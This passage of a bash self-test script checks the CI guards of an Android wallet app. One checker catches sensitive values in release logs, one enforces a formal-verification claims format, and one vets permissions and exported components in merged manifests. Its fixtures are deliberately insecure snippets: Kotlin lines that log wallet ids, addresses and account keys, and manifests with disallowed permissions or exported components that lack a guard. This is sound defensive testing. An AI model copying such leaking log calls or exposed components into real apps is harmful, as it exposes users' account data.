expect_fail "an account identity in a release log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.w("P", "balance ${snapshot.confirmedSats} sats")'
expect_fail "a balance in sats in a release log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'Log.d("P", "tx ${tx.netSats}")'
expect_fail "a transaction net amount in sats in a release log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'if (BuildConfig.DEBUG) Log.println(Log.WARN, "P", "scan of ${snapshot.key}")'
expect_pass "a println inside a BuildConfig.DEBUG statement" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'import android.util.Log as AndroidLog
class Probe { fun f(walletId: String) { AndroidLog.w("P", "account ${walletId}") } }'
expect_fail "a wallet id through an import alias of Log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'val log = Log
class Probe { fun f(address: String) { log.d("P", "to $address") } }'
expect_fail "an address through a variable alias of Log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'fun logit(m: String) { Log.w("P", m) }
class Probe { fun f(snapshot: Any) { logit("scan of ${snapshot.key}") } }'
expect_fail "an account key passed to a helper that writes to Log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'fun logit(m: String) { Log.w("P", m) }
class Probe { fun f(snapshot: Any) { logit("scan of ${snapshot.size}") } }'
expect_pass "a non-sensitive literal passed to a helper that writes to Log" "$logids" "$work/tree"
log_tree lumio/src/main/java/app/lumio/Probe.kt 'fun dbg(m: String) { if (BuildConfig.DEBUG) Log.d("P", m) }
class Probe { fun f(walletId: String) { dbg("account ${walletId}") } }'
expect_pass "a helper whose Log call is gated by BuildConfig.DEBUG" "$logids" "$work/tree"
expect_pass "the repository sources" "$logids"

# --- check-fs-claims.sh (#660, plan 3.7): each case changes one file of a fresh tree that holds the seven legacy FS documents,
# one converted document (fs-990) and the evidence its claims name. The tree's checker copy lists those seven as its LEGACY, so
# rules 7 and 8 run on the fixture alone. Each rule 1 to 9 has a case that fails with its own message.
claims=$root/scripts/ci/check-fs-claims.sh
claims_copy=$work/claims/scripts/ci/check-fs-claims.sh
legacy_docs=(fs-655-vault-fail-closed-wipe.md fs-656-shown-equals-signed.md fs-657-key-scope-boundaries.md
    fs-658-fee-and-amount-arithmetic.md fs-659-canonical-encodings.md fs-660-registry-step-coverage.md fs-661-pairing-and-transport.md)
claims_legacy_row='LEGACY: not yet in the claims format. Its status words do not follow the evidence ladder.'
claims_tree() {
    # claims_tree: a tree that passes check-fs-claims.sh.
    local t=$work/claims doc
    rm -rf "$t"
    mkdir -p "$t/docs/formal-verification/issues" "$t/scripts/ci" "$t/islands/src" "$t/islands/lean" "$t/core/src/main/kotlin" \
        "$t/core/src/test/kotlin" "$t/chains/x/src/test/resources"
    printf '# Formal Verification\n\n| Issue | Specification | Status |\n| :--- | :--- | :--- |\n' >"$t/docs/formal-verification/README.md"
    : >"$t/scripts/ci/fs-claims-legacy.txt"
    for doc in "${legacy_docs[@]}"; do
        printf '# A legacy document\n\nIt says what it does.\n' >"$t/docs/formal-verification/$doc"
        printf '| #1 | [Doc](%s) | %s |\n' "$doc" "$claims_legacy_row" >>"$t/docs/formal-verification/README.md"
        printf '%s 0\n' "$doc" >>"$t/scripts/ci/fs-claims-legacy.txt"
    done
    python3 -I -c 'import sys; s = open(sys.argv[1]).read(); old = "LEGACY = ()\n"; assert s.count(old) == 1; open(sys.argv[2], "w").write(s.replace(old, "LEGACY = (\n" + "".join(f"    \"{d}\",\n" for d in sys.argv[3:]) + ")\n"))' \
        "$root/scripts/ci/check-fs-claims.sh" "$t/scripts/ci/check-fs-claims.sh" "${legacy_docs[@]}"
    chmod +x "$t/scripts/ci/check-fs-claims.sh"
    printf '| #990 | [FS-990](fs-990-fixture.md) | %s |\n' \
        'P1 EXECUTED; P2 ASSUMED. Open lines: 3. Accepted lines: 1. Outside facts: 2.' >>"$t/docs/formal-verification/README.md"
    printf '# Accepted Gaps\n\n- fs-990-fixture.md P2.2 2026-12-01 Values are tested.\n' >"$t/docs/formal-verification/accepted-gaps.md"
    cat >"$t/docs/formal-verification/fs-990-fixture.md" <<'MD'
# FS-990: Fixture

## Claims
### Scope
- P1 Every call is shown. — FULL
- P2 No value is dropped. — PART: dates are not covered [OPEN]
### Our Code
- P1.1 The gate is sealed. [COMPILED: SealedGate]
- P1.2 The sum never overflows. [PROVED: sum_never_overflows]
- P2.1 The copy keeps every value. [PROVED: copy_keeps_values]
- P2.2 Values are tested. [TESTED: GateTest] [accepted 2026-12-01]
### Copies
- C1 (P2) Copy.lean is a copy of Gate.show. [GUARDED: pinCheck] [OPEN]
### Outside Facts
- M1 (P1) The router 0x66a9: coin enters it by the value sent. [EXECUTED: m1-]
- L1 (P2) web3j 6.1.0: it encodes as the standard says. [ASSUMED] [OPEN]
## Notes
Notes explain. They are not claims, and nothing below is evidence.
MD
    printf '1. Every call is shown. (P1, P1.1, P1.2, M1)\n2. No value is dropped. (P2, P2.1, P2.2, C1, L1)\n' >"$t/docs/formal-verification/issues/990.md"
    printf '#[cfg(kani)]\n#[kani::proof]\n#[kani::unwind(2)]\nfn sum_never_overflows() {}\n' >"$t/islands/src/lib.rs"
    printf 'theorem copy_keeps_values : True := trivial\ntheorem other_keeps_values : True := trivial\n#eval pinCheck "Gate.kt" none "a" "b"\n' >"$t/islands/lean/Copy.lean"
    printf 'theorem other_copy_keeps_values : True := trivial\ndef pinCheck (f : String) : Unit := ()\n#eval pinCheck "Other.kt"\n' >"$t/islands/lean/Other.lean"
    printf 'class SealedGate private constructor()\n' >"$t/core/src/main/kotlin/Gate.kt"
    printf 'class GateTest\n' >"$t/core/src/test/kotlin/GateTest.kt"
    printf 'm1-value-sent\tin\tout\n' >"$t/chains/x/src/test/resources/demo-cases.tsv"
}
claims_edit() {
    # claims_edit <file under the tree> <python expression of the new text from the old text, named t>
    python3 -I -c 'import sys; p = sys.argv[1]; t = open(p).read(); n = eval(sys.argv[2]); assert n != t, "no change"; open(p, "w").write(n)' \
        "$work/claims/$1" "$2"
}
expect_claims_error() {
    # expect_claims_error <name> <fixed text the error names> [option...]: check-fs-claims.sh rejects the tree with that message.
    local name=$1 text=$2 output
    shift 2
    if output=$("$claims_copy" "$@" "$work/claims" 2>&1); then
        fail "$name was accepted"
    elif ! grep -qF -- "$text" <<<"$(grep 'error:' <<<"$output")"; then
        fail "$name was rejected without the message '$text': $output"
    fi
}
fv=docs/formal-verification
claims_tree
expect_pass "a tree that follows the claims rules" "$claims_copy" "$work/claims"
# Rule 1: every document is converted or legacy; a converted one leaves the list; a name never joins it.
claims_tree
printf '# A new document\n' >"$work/claims/$fv/fs-991-new.md"
expect_claims_error "a new FS document that is not converted" "fs-991-new.md: is neither converted (no '## Claims') nor on the legacy list; a new FS document is born converted (rule 1)"
claims_tree
cp "$work/claims/$fv/fs-990-fixture.md" "$work/claims/$fv/fs-655-vault-fail-closed-wipe.md"
expect_claims_error "a converted document still on the legacy list" "fs-655-vault-fail-closed-wipe.md: is converted (it has '## Claims') and still on the legacy list"
claims_tree
printf 'fs-990-fixture.md 0\n' >>"$work/claims/scripts/ci/fs-claims-legacy.txt"
expect_claims_error "a name that joins fs-claims-legacy.txt" "fs-990-fixture.md is not on the legacy list of check-fs-claims.sh; a name never joins it (rule 1)"
# Rule 2: a copy is GUARDED or EXECUTED and an outside fact EXECUTED or ASSUMED, so PROVED there is refused (#2618).
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Outside Facts\n", "### Outside Facts\n- O1 (P1) The router keeps the value sent. [PROVED: sum_never_overflows]\n")'
expect_claims_error "PROVED on an outside fact" "PROVED is not allowed under '### Outside Facts'"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("- C1 (P2) Copy.lean", "- C2 (P2) Copy.lean is a copy of Gate.show. [PROVED: copy_keeps_values]\n- C1 (P2) Copy.lean")'
expect_claims_error "PROVED on a copy" "PROVED is not allowed under '### Copies'"
# Rule 3 (#2618): EXECUTED names a test or a script that the gate runs, not any repository file.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: docs/formal-verification/README.md]")'
expect_claims_error "EXECUTED on a repository file that no gate runs (#2618)" "EXECUTED names docs/formal-verification/README.md, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs"
claims_tree
cp "$root/scripts/ci/kani-gate.sh" "$work/claims/scripts/ci/kani-gate.sh"
printf 'run_kani() {\n    "$ROOT/scripts/ci/kani-gate.sh" check\n}\n' >"$work/claims/scripts/ci/run-step.sh"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: scripts/ci/kani-gate.sh]")'
expect_pass "EXECUTED on a script that run-step.sh runs (#2618)" "$claims_copy" "$work/claims"
# Rule 3: a name that only the self-test holds is not a name of the source, test or scripts/ci trees (#2617).
claims_tree
printf 'UnderSelftestOnly\n' >>"$work/claims/scripts/ci/selftest-guards.sh"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "[COMPILED: UnderSelftestOnly]")'
expect_claims_error "a COMPILED name that only the self-test holds" "COMPILED names UnderSelftestOnly, which is not a whole word"
# Rule 2: the shape of the claims list.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Copies\n", "### Copies\nSome prose.\n")'
expect_claims_error "prose between Claims and Notes" "a line is neither one of the four headings nor a claim line (rule 2)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("- P1.2 ", "- P1.1 ")'
expect_claims_error "a repeated ID" "the ID P1.1 repeats (first at line 8) (rule 2)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("The gate is sealed.", "The gate is sealed" + " and sealed" * 18 + ".")'
expect_claims_error "a sentence over 200 characters" "more than 200 (rule 2)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "")'
expect_claims_error "a claim with no word" "the line has no word of the ladder (rule 2)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "[COMPILED: SealedGate] [PROVED: sum_never_overflows]")'
expect_claims_error "a claim with two words" "the line has two words"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "[VERIFIED: SealedGate]")'
expect_claims_error "a word outside the ladder" "[VERIFIED: SealedGate] is not a word of the ladder"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[TESTED: GateTest]", "[ASSUMED]")'
expect_claims_error "ASSUMED under Our Code" "ASSUMED is not allowed under '### Our Code'"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[GUARDED: pinCheck] [OPEN]", "[ASSUMED] [OPEN]")'
expect_claims_error "ASSUMED on a copy line" "ASSUMED is not allowed under '### Copies'"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "[EXECUTED: m1-]")'
expect_claims_error "EXECUTED under Our Code" "EXECUTED is not allowed under '### Our Code'"
# Rule 3: every name exists.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[PROVED: sum_never_overflows]", "[PROVED: sum_never_wraps]")'
expect_claims_error "a PROVED name that is no harness and no theorem" "PROVED names sum_never_wraps, which is neither a #[kani::proof] function in islands/src/ nor a theorem in islands/lean/ (rule 3)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "[COMPILED: SealedDoor]")'
expect_claims_error "a COMPILED name found nowhere" "COMPILED names SealedDoor, which is not a whole word in the source, test or scripts/ci trees (rule 3)"
claims_tree
printf '# ZetaFrobnicator is only mentioned in this comment\n' >"$work/claims/scripts/ci/zeta-notes.sh"
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Copies\n", "- P1.3 A name that only a comment holds. [COMPILED: ZetaFrobnicator]\n### Copies\n")'
expect_claims_error "a COMPILED name that only a comment in scripts/ci holds (#2617)" "COMPILED names ZetaFrobnicator, which is not a whole word in the source, test or scripts/ci trees (rule 3)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Copies\n", "- P1.3 A script the gate runs. [COMPILED: check-fs-claims.sh]\n### Copies\n")'
claims_edit "$fv/issues/990.md" 't.replace("(P1, ", "(P1, P1.3, ")'
expect_pass "a COMPILED name that is an existing script under scripts/" "$claims_copy" "$work/claims"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Copies\n", "- P1.3 A script that does not exist. [GUARDED: check-nonexistent.sh] [OPEN]\n### Copies\n")'
expect_claims_error "a GUARDED name that is a .sh script that does not exist (#2617)" "GUARDED names check-nonexistent.sh, which is not a whole word in the source, test or scripts/ci trees (rule 3)"
claims_tree
printf '// #[test]\nfn commented_test_fn() {}\n' >"$work/claims/islands/src/lib.rs"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: commented_test_fn]")'
expect_claims_error "an EXECUTED Rust test named only in a comment (#2617)" "EXECUTED names commented_test_fn, which is not a test"
# Rule 3 (PR #2644): a Rust #[test] function is TESTED or EXECUTED evidence only while a CI step runs cargo test. FS-659 P4.2 and
# P4.1b each named Rust tests that no CI step ran.
claims_tree
printf '#[test]\nfn rust_only_test() {}\n' >>"$work/claims/islands/src/lib.rs"
printf '# cargo test is not run here\nrun_kani() {\n    cargo kani\n}\n' >"$work/claims/scripts/ci/run-step.sh"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[TESTED: GateTest]", "[TESTED: rust_only_test]")'
expect_claims_error "a TESTED Rust test while no CI step runs cargo test" "TESTED names rust_only_test, a Rust #[test] function, and no step of scripts/ci/run-step.sh or .github/workflows runs cargo test"
printf 'run_islands_tests() {\n    (cd "$ROOT/islands" && cargo test --lib)\n}\n' >>"$work/claims/scripts/ci/run-step.sh"
expect_pass "a TESTED Rust test while run-step.sh runs cargo test" "$claims_copy" "$work/claims"
claims_tree
printf '#[test]\nfn rust_only_test() {}\n' >>"$work/claims/islands/src/lib.rs"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: rust_only_test]")'
expect_claims_error "an EXECUTED Rust test while no CI step runs cargo test" "EXECUTED names rust_only_test, which is not a test"
mkdir -p "$work/claims/.github/workflows"
printf 'jobs:\n  islands:\n    steps:\n      - run: cargo test --manifest-path islands/Cargo.toml\n' >"$work/claims/.github/workflows/ci.yml"
expect_pass "an EXECUTED Rust test while a workflow runs cargo test" "$claims_copy" "$work/claims"
claims_tree
printf '// #[kani::proof]\nfn commented_harness() {}\n' >"$work/claims/islands/src/lib.rs"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[PROVED: sum_never_overflows]", "[PROVED: commented_harness]")'
expect_claims_error "a PROVED harness named only in a comment (#2617)" "PROVED names commented_harness, which is neither"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: m2-]")'
expect_claims_error "an EXECUTED case that no cases file holds" "EXECUTED names m2-, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs, or the start of a case name in a *-cases.tsv under src/test/resources (rule 3)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: GateTest, m1-value]")'
expect_pass "EXECUTED names that are a declared test and a whole part of a case name" "$claims_copy" "$work/claims"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: chains/x/src/test/resources/demo-cases.tsv]")'
expect_claims_error "EXECUTED on a cases file (not a test or a script; #2618)" "EXECUTED names chains/x/src/test/resources/demo-cases.tsv, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: SealedGate]")'
expect_claims_error "an EXECUTED name declared outside the test trees" "EXECUTED names SealedGate, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs, or the start of a case name in a *-cases.tsv under src/test/resources (rule 3)"
claims_tree
printf '// AgreementTest runs both.\nval note = "class AgreementTest"\n' >>"$work/claims/core/src/test/kotlin/GateTest.kt"
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: AgreementTest]")'
expect_claims_error "an EXECUTED name that only a comment and a string hold" "EXECUTED names AgreementTest, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs, or the start of a case name in a *-cases.tsv under src/test/resources (rule 3)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: m1-val]")'
expect_claims_error "an EXECUTED name that stops inside a part of a case name" "EXECUTED names m1-val, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs, or the start of a case name in a *-cases.tsv under src/test/resources (rule 3)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[EXECUTED: m1-]", "[EXECUTED: /etc/hosts]")'
expect_claims_error "an EXECUTED file outside the repository" "EXECUTED names /etc/hosts, which is not a test, a script under scripts/ that run-step.sh or .github/workflows runs, or the start of a case name in a *-cases.tsv under src/test/resources (rule 3)"
# Rule 4: a PROVED theorem of a pinned Lean file needs a copy line for that file.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[PROVED: copy_keeps_values]", "[PROVED: other_copy_keeps_values]")'
expect_claims_error "a pinned Lean file with no copy line" "PROVED names other_copy_keeps_values of Other.lean, which calls pinCheck, and fs-990-fixture.md has no copy line for Other.lean (rule 4)"
# Rule 5: open or accepted, and accepted only with its line in accepted-gaps.md.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[accepted 2026-12-01]", "[accepted 2026-12-02]")'
expect_claims_error "an acceptance accepted-gaps.md does not hold" "P2.2 is [accepted 2026-12-02] and docs/formal-verification/accepted-gaps.md has no line '- fs-990-fixture.md P2.2 2026-12-02"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[ASSUMED] [OPEN]", "[ASSUMED]")'
expect_claims_error "an ASSUMED line with no tag" "L1 is not done and has neither [OPEN] nor [accepted DATE] (rule 5)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("dates are not covered [OPEN]", "dates are not covered")'
expect_claims_error "a PART scope line with no tag" "P2 is not done and has neither [OPEN] nor [accepted DATE] (rule 5)"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Copies\n", "- P1.3 The gate is argued. [ARGUED]\n### Copies\n")'
expect_claims_error "an ARGUED line, which names no evidence, with no tag" "P1.3 is not done and has neither [OPEN] nor [accepted DATE] (rule 5)"
# Rule 5 (Decision 2026-12-10): a not-done line that names its evidence needs no tag.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[TESTED: GateTest] [accepted 2026-12-01]", "[TESTED: GateTest]")'
claims_edit "$fv/fs-990-fixture.md" 't.replace("[GUARDED: pinCheck] [OPEN]", "[GUARDED: pinCheck]")'
"$claims_copy" --write "$work/claims" >/dev/null 2>&1 || fail "check-fs-claims.sh --write failed on TESTED and GUARDED lines with evidence and no tag"
expect_pass "TESTED and GUARDED lines that name their evidence and carry no tag" "$claims_copy" "$work/claims"
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("[COMPILED: SealedGate]", "[COMPILED: SealedGate] [OPEN]")'
expect_claims_error "a done line marked open" "P1.1 is done (COMPILED) and carries [OPEN] (rule 5)"
# Rule 6: the README row of a converted document is the text the script makes; --write restores it.
claims_tree
claims_edit "$fv/README.md" 't.replace("P1 EXECUTED; P2 ASSUMED.", "P1 PROVED; P2 PROVED.")'
expect_claims_error "a converted README row written by hand" "the status of fs-990-fixture.md is not the text made from its claims list (run check-fs-claims.sh --write): 'P1 EXECUTED; P2 ASSUMED. Open lines: 3. Accepted lines: 1. Outside facts: 2.' (rule 6)"
"$claims_copy" --write "$work/claims" >/dev/null 2>&1 || fail "check-fs-claims.sh --write did not restore the README rows"
expect_pass "the README rows after --write" "$claims_copy" "$work/claims"
# Rule 6 (R1): a property takes the lowest word of all its lines, accepted ones included: P3 has a PROVED line and an accepted TESTED line.
claims_tree
claims_edit "$fv/fs-990-fixture.md" 't.replace("### Copies\n", "- P3.1 The seal holds. [PROVED: sum_never_overflows]\n- P3.2 The seal is tested. [TESTED: GateTest] [accepted 2026-12-01]\n### Copies\n")'
printf -- '- fs-990-fixture.md P3.2 2026-12-01 The seal is tested.\n' >>"$work/claims/$fv/accepted-gaps.md"
printf '3. The seal holds. (P3.1, P3.2)\n' >>"$work/claims/$fv/issues/990.md"
"$claims_copy" --write "$work/claims" >/dev/null 2>&1 || fail "check-fs-claims.sh --write did not write the README rows"
grep -qF 'P3 TESTED' "$work/claims/$fv/README.md" || fail "P3 (a PROVED line and an accepted TESTED line) is not TESTED in the README row: $(grep 'fs-990' "$work/claims/$fv/README.md")"
expect_pass "a property whose accepted line is its lowest word" "$claims_copy" "$work/claims"
# Rule 7: the README row of a legacy document is the fixed LEGACY text.
claims_tree
claims_edit "$fv/README.md" 't.replace("| [Doc](fs-659-canonical-encodings.md) | LEGACY: not yet in the claims format.", "| [Doc](fs-659-canonical-encodings.md) | Proved for every input.")'
expect_claims_error "a legacy README row written by hand" "the status of legacy fs-659-canonical-encodings.md is not exactly '$claims_legacy_row' (rule 7)"
# Rule 8: a legacy document cannot gain a line with a universal word, and a lower count must be written down.
claims_tree
printf 'The check never fails open.\n' >>"$work/claims/$fv/fs-657-key-scope-boundaries.md"
expect_claims_error "a legacy document that gains a universal line" "fs-657-key-scope-boundaries.md: has 1 lines with a universal word (never, always, every, no, only), more than the 0 in scripts/ci/fs-claims-legacy.txt; a legacy document cannot gain one (rule 8)"
claims_tree
printf 'The check runs `every` time and on `no` input.\n' >>"$work/claims/$fv/fs-657-key-scope-boundaries.md"
expect_pass "universal words inside code spans" "$claims_copy" "$work/claims"
claims_tree
claims_edit scripts/ci/fs-claims-legacy.txt 't.replace("fs-661-pairing-and-transport.md 0", "fs-661-pairing-and-transport.md 2")'
expect_claims_error "a legacy count that is higher than the document" "fs-661-pairing-and-transport.md: has 0 lines with a universal word, fewer than the 2 in scripts/ci/fs-claims-legacy.txt; lower its number to 0 (rule 8)"
# Rule 9: the issue text cites every claim ID of its document, and no other ID.
claims_tree
claims_edit "$fv/issues/990.md" 't.replace(", L1)", ")")'
expect_claims_error "a claim ID that no sentence of the issue text cites" "L1 is cited in no sentence of docs/formal-verification/issues/990.md"
claims_tree
claims_edit "$fv/issues/990.md" 't.replace("(P1, ", "(P1, P9.9, ")'
expect_claims_error "an issue text that cites an ID the claims list lacks" "docs/formal-verification/issues/990.md:1: cites P9.9, which is not a claim ID of fs-990-fixture.md"
claims_tree
rm "$work/claims/$fv/issues/990.md"
expect_claims_error "a converted document with no issue text" "fs-990-fixture.md: has no issue text docs/formal-verification/issues/990.md"
# --closable: only a converted document with no [OPEN] line.
claims_tree
expect_claims_error "--closable on a document with open lines" "fs-990-fixture.md:6: P2 is [OPEN]" --closable fs-990-fixture.md
expect_claims_error "--closable on a legacy document" "fs-655-vault-fail-closed-wipe.md is not converted to the claims format" --closable fs-655-vault-fail-closed-wipe.md
claims_edit "$fv/fs-990-fixture.md" 't.replace(" [OPEN]", " [accepted 2026-12-01]")'
printf -- '- fs-990-fixture.md %s 2026-12-01 Accepted.\n' P2 C1 L1 >>"$work/claims/$fv/accepted-gaps.md"
"$claims_copy" --write "$work/claims" >/dev/null 2>&1 || fail "check-fs-claims.sh --write failed on a document with every gap accepted"
expect_pass "--closable on a document with every gap accepted" "$claims_copy" --closable fs-990-fixture.md "$work/claims"
expect_pass "the repository FS documents" "$claims"

# --- check-manifest.sh (#3889): a copy runs in a scratch tree with a stub gradlew that leaves the prewritten merged manifests alone.
manifest_tree() {
    # manifest_tree <extra :lumio release permission, or none> <allowBackup of :app> <of :lumio debug> <of :lumio release>; an attribute text, or none.
    # APP_DEBUG_COMPONENTS, LUMIO_DEBUG_COMPONENTS, APP_RELEASE_COMPONENTS and LUMIO_RELEASE_COMPONENTS, when set, are one component element put in
    # the matching merged manifest (#4175, #4243, #4326).
    rm -rf "$work/mf"
    mkdir -p "$work/mf/scripts/ci"
    cp "$root/scripts/ci/check-manifest.sh" "$root/scripts/ci/check-cleartext-sources.sh" "$root/scripts/ci/lumio-permissions.txt" \
        "$root/scripts/ci/exported-components.txt" "$work/mf/scripts/ci/"
    printf '#!/usr/bin/env bash\necho "$*" >>"$(dirname "$0")/gradlew-args"\nexit 0\n' >"$work/mf/gradlew"
    chmod +x "$work/mf/gradlew"
    local module variant task extra backup components
    for module in app lumio; do
        for variant in debug release; do
            task=processDebugMainManifest
            [ "$variant" = release ] && task=processReleaseMainManifest
            extra=""
            components=""
            [ "$module" = app ] && [ "$variant" = debug ] && components="${APP_DEBUG_COMPONENTS:-}"
            [ "$module" = lumio ] && [ "$variant" = debug ] && components="${LUMIO_DEBUG_COMPONENTS:-}"
            [ "$module" = app ] && [ "$variant" = release ] && components="${APP_RELEASE_COMPONENTS:-}"
            [ "$module" = lumio ] && [ "$variant" = release ] && components="${LUMIO_RELEASE_COMPONENTS:-}"
            if [ "$module" = lumio ] && [ "$variant" = release ] && [ "$1" != none ]; then
                extra="<uses-permission android:name=\"$1\"/>"
            fi
            backup="$2"
            [ "$module" = lumio ] && [ "$variant" = debug ] && backup="$3"
            [ "$module" = lumio ] && [ "$variant" = release ] && backup="$4"
            [ "$backup" = none ] && backup=""
            mkdir -p "$work/mf/$module/build/intermediates/merged_manifest/$variant/$task"
            printf '<manifest xmlns:android="http://schemas.android.com/apk/res/android">%s\n<application %s>\n%s\n</application></manifest>\n' "$extra" "$backup" "$components" \
                >"$work/mf/$module/build/intermediates/merged_manifest/$variant/$task/AndroidManifest.xml"
        done
    done
}
manifest_guard=$work/mf/scripts/ci/check-manifest.sh
off='android:allowBackup="false"'
on='android:allowBackup="true"'
manifest_tree none "$off" "$off" "$off"
expect_pass "merged manifests that match the allow-list" "$manifest_guard"
for task in :app:processDebugMainManifest :app:processReleaseMainManifest :lumio:processDebugMainManifest :lumio:processReleaseMainManifest; do
    grep -q -- "$task" "$work/mf/gradlew-args" || fail "check-manifest.sh did not ask Gradle for $task"
done
manifest_tree android.permission.CAMERA "$off" "$off" "$off"
expect_pass "an allow-listed permission in the :lumio release manifest" "$manifest_guard"
manifest_tree android.permission.READ_CONTACTS "$off" "$off" "$off"
expect_fail "a permission outside the allow-list in the :lumio release manifest" "$manifest_guard"
manifest_tree com.google.android.gms.permission.AD_ID "$off" "$off" "$off"
expect_fail "a permission outside the android.permission namespace in the :lumio release manifest" "$manifest_guard"
manifest_tree none "$on" "$off" "$off"
expect_fail "allowBackup true in the :app manifest" "$manifest_guard"
manifest_tree none "$off" "$on" "$off"
expect_fail "allowBackup true in the :lumio debug manifest" "$manifest_guard"
manifest_tree none "$off" "$off" "$on"
expect_fail "allowBackup true in the :lumio release manifest" "$manifest_guard"
manifest_tree none "$off" "$off" none
expect_fail "allowBackup missing in the :lumio release manifest" "$manifest_guard"
manifest_tree none "$off" "$off" "$off"
rm "$work/mf/lumio/build/intermediates/merged_manifest/release/processReleaseMainManifest/AndroidManifest.xml"
expect_fail "a missing :lumio release manifest" "$manifest_guard"
manifest_tree none "$off" "$off" "$off"
rm "$work/mf/app/build/intermediates/merged_manifest/release/processReleaseMainManifest/AndroidManifest.xml"
expect_fail "a missing :app release manifest" "$manifest_guard"

# A debug build exports no component that the release build does not export (#4175), except a debug entry that names DUMP.
manifest_tree none "$off" "$off" "$off"
APP_DEBUG_COMPONENTS='<activity android:name="androidx.activity.ComponentActivity" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_fail "an exported Compose test activity in the :app debug manifest" "$manifest_guard"
APP_DEBUG_COMPONENTS='<activity android:name="app.lensly.ui.wallet.WalletPreviewActivity" android:exported="true" android:permission="android.permission.DUMP"/>' manifest_tree none "$off" "$off" "$off"
expect_pass "a DUMP-guarded debug entry of :app" "$manifest_guard"
APP_DEBUG_COMPONENTS='<activity android:name="app.lensly.ui.wallet.WalletPreviewActivity" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_fail "a debug entry of :app that does not name DUMP" "$manifest_guard"
APP_DEBUG_COMPONENTS='<activity android:name="androidx.activity.ComponentActivity" android:exported="true" android:permission="android.permission.DUMP"/>' manifest_tree none "$off" "$off" "$off"
expect_fail "an exported component that is not on the allow-list, guarded by DUMP, in the :app debug manifest" "$manifest_guard"
LUMIO_DEBUG_COMPONENTS='<activity android:name="androidx.activity.ComponentActivity" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_fail "an exported Compose test activity in the :lumio debug manifest" "$manifest_guard"
LUMIO_DEBUG_COMPONENTS='<activity android:name="app.lumio.DebugEntry" android:exported="true" android:permission="android.permission.DUMP"/>' manifest_tree none "$off" "$off" "$off"
expect_pass "a DUMP-guarded debug entry of :lumio" "$manifest_guard"
LUMIO_DEBUG_COMPONENTS='<activity android:name="app.lumio.DebugEntry" android:exported="true"/>' manifest_tree none "$off" "$off" "$off"
expect_fail "a debug entry of :lumio that does not name DUMP" "$manifest_guard"
manifest_tree none "$off" "$off" "$off"

# The release manifests export only the components on the allow-list in exported-components.txt (#4326).
APP_RELEASE_COMPONENTS='<activity android:name="app.lensly.MainActivity" android:exported="true"/><receiver android:name="androidx.profileinstaller.ProfileInstallReceiver" android:exported="true" android:permission="android.permission.DUMP"/>' \
    manifest_tree none "$off" "$off" "$off"
expect_pass "the allow-listed components in the :app release manifest" "$manifest_guard"
